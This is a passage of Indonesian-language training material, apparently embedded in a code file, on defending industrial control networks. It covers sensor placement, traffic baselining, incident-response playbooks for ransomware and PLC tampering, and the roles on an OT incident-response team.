1. **Antara Level 3 dan Level 2** — traffic dari SCADA ke PLC/DCS
2. **Antara Level 2 dan Level 1** — PLC ke field device
3. **Di semua switch Level 2** — HMI, EWS komunikasi
4. **IDMZ border** — semua traffic masuk/keluar OT

**Contoh deployment:**
\`\`\`
SCADA Server
    │ (SPAN port 1)
[Switch Level 3] ──[TAP]── [Firewall] ──[TAP]── [Switch Level 2]
                                │                       │
                         (TAP to sensor)         (SPAN port 2)
                                │                       │
                         [Passive Sensor / IDS]←────────┘
\`\`\`

---

### Baseline & Anomaly Detection

**Langkah baselining:**
1. Deploy passive sensor selama 2–4 minggu tanpa alert
2. Kumpulkan: komunikasi normal, protokol yang digunakan, device yang ada
3. Dokumentasikan semua legitimate communication pair
4. Set threshold untuk: new device, new communication, volume spike
5. Enable alerting dan tune selama 2–4 minggu berikutnya

**Teknik baselining:**
- **Whitelist-based**: hanya allow known-good communication
- **Statistical**: alert saat traffic melebihi n standard deviations dari mean
- **ML-based**: model belajar pattern normal, alert untuk outlier`,

"playbooks": `## Playbooks: Ransomware & PLC Tampering

Incident Response di OT memerlukan playbook yang spesifik — prioritas berbeda dari IT, keputusan berdampak pada keselamatan manusia, dan prosedur operasi manual harus siap dijalankan.

### Prinsip Utama IR OT

**Safety First, Always:**
> Keselamatan manusia dan integritas proses selalu menjadi prioritas pertama, di atas segalanya — termasuk di atas investigation dan evidence preservation.

**Jangan Terburu-buru:**
Di IT, respons cepat biasanya baik. Di OT, tindakan terburu-buru bisa memperburuk situasi:
- Shutdown process yang salah bisa menyebabkan ledakan atau spill
- Memutus koneksi controller bisa menyebabkan process drift ke kondisi unsafe
- Selalu konsultasikan dengan operations engineer sebelum tindakan

---

### Playbook 1: Ransomware di OT Network

**Fase 1: Deteksi & Identifikasi (0–30 menit)**

\`\`\`
DETEKSI INDIKASI:
□ File encryption aktif di workstation/server
□ Ransom note muncul di desktop
□ Antivirus/EDR alert mass ransomware
□ SIEM alert lateral movement masif

VERIFIKASI:
□ Konfirmasi scope: hanya IT, atau sudah mencapai Level 3 OT?
□ Apakah historian, EWS, atau SCADA server terdampak?
□ Apakah ada koneksi aktif ke PLC/DCS yang mencurigakan?
□ Cek status PLC: masih running normal?
\`\`\`

**Fase 2: Containment (30–120 menit)**

\`\`\`
KEPUTUSAN KRITIS: Isolasi atau Tidak?

Jika proses masih berjalan normal dan PLC tidak terdampak:
→ OPSI A: Isolasi jaringan IT dari OT (putus koneksi IDMZ)
           Biarkan OT berjalan dalam mode isolated

Jika PLC/DCS sudah terdampak atau dicurigai:
→ OPSI B: Eskalasi ke Operations Manager + Safety Officer
           Pertimbangkan controlled shutdown sebelum safety hazard terjadi
           JANGAN shutdown mendadak tanpa prosedur

TINDAKAN CONTAINMENT (jika aman):
□ Isolasi VLAN yang terdampak
□ Block semua koneksi ke IDMZ
□ Disable remote access vendor
□ Pertahankan monitoring (jangan matikan sensor passive)
\`\`\`

**Fase 3: Eradication & Recovery**

\`\`\`
□ Restore dari backup yang diketahui bersih (pre-infection)
□ Verifikasi integritas backup sebelum restore
□ Re-image workstation yang terdampak
□ Verifikasi PLC program tidak diubah:
  - Compare checksum dengan backup terakhir
  - Review program secara manual jika perlu
□ Patch vulnerability yang dieksploitasi sebelum reconnect
\`\`\`

---

### Playbook 2: Suspected PLC Tampering

**Indikasi PLC Tampering:**
- Program checksum mismatch dengan backup
- Operator melihat behavior proses yang tidak normal
- Perubahan scan cycle time yang tidak explained
- Koneksi ke EWS di luar maintenance window
- Anomali di historian data (nilai yang tidak sesuai kondisi fisik)

**Fase 1: Preserve & Investigate (Jangan Reset!)**

\`\`\`
□ JANGAN reboot atau reset PLC dulu — ini akan menghapus evidence
□ Capture memory state jika tools tersedia
□ Download program dari PLC ke laptop forensik (isolated)
□ Compare dengan backup menggunakan vendor tools atau manual review
□ Document semua perbedaan
□ Cek PLC audit log (jika ada): kapan program terakhir di-download/upload
□ Review network logs: koneksi ke PLC dalam 30–90 hari terakhir
\`\`\`

**Fase 2: Assess Risk**

\`\`\`
□ Apa perubahan yang ditemukan di program?
□ Apakah perubahan bisa menyebabkan safety hazard?
□ Kapan perubahan terjadi? (PLC audit log, network log)
□ Apakah proses sedang berjalan dengan program yang dimodifikasi?

Jika perubahan bisa menyebabkan bahaya:
→ SEGERA eskalasi ke Safety Officer
→ Evaluasi controlled shutdown
→ Jangan biarkan proses berjalan hingga analisis selesai
\`\`\`

**Fase 3: Restore & Verify**

\`\`\`
□ Restore program PLC dari backup yang verified clean
□ Verifikasi program setelah restore (download ulang, compare)
□ Test di offline mode sebelum reconnect ke process
□ Monitor ketat setelah startup
□ Lakukan vulnerability assessment: bagaimana attacker bisa akses EWS?
\`\`\`

---

### Tim IR OT: Who Does What

| Peran | Tanggung Jawab |
|-------|----------------|
| **OT Security Lead** | Koordinasi, keputusan teknis, eskalasi |
| **Operations Engineer** | Penilaian dampak proses, keputusan shutdown |
| **Safety Officer** | Override semua keputusan jika ada safety risk |
| **IT Security** | Analisis malware, network forensics |
| **Vendor (OEM)** | Technical support jika butuh expertise spesifik |
| **Management** | Keputusan bisnis, komunikasi eksternal |`,
};
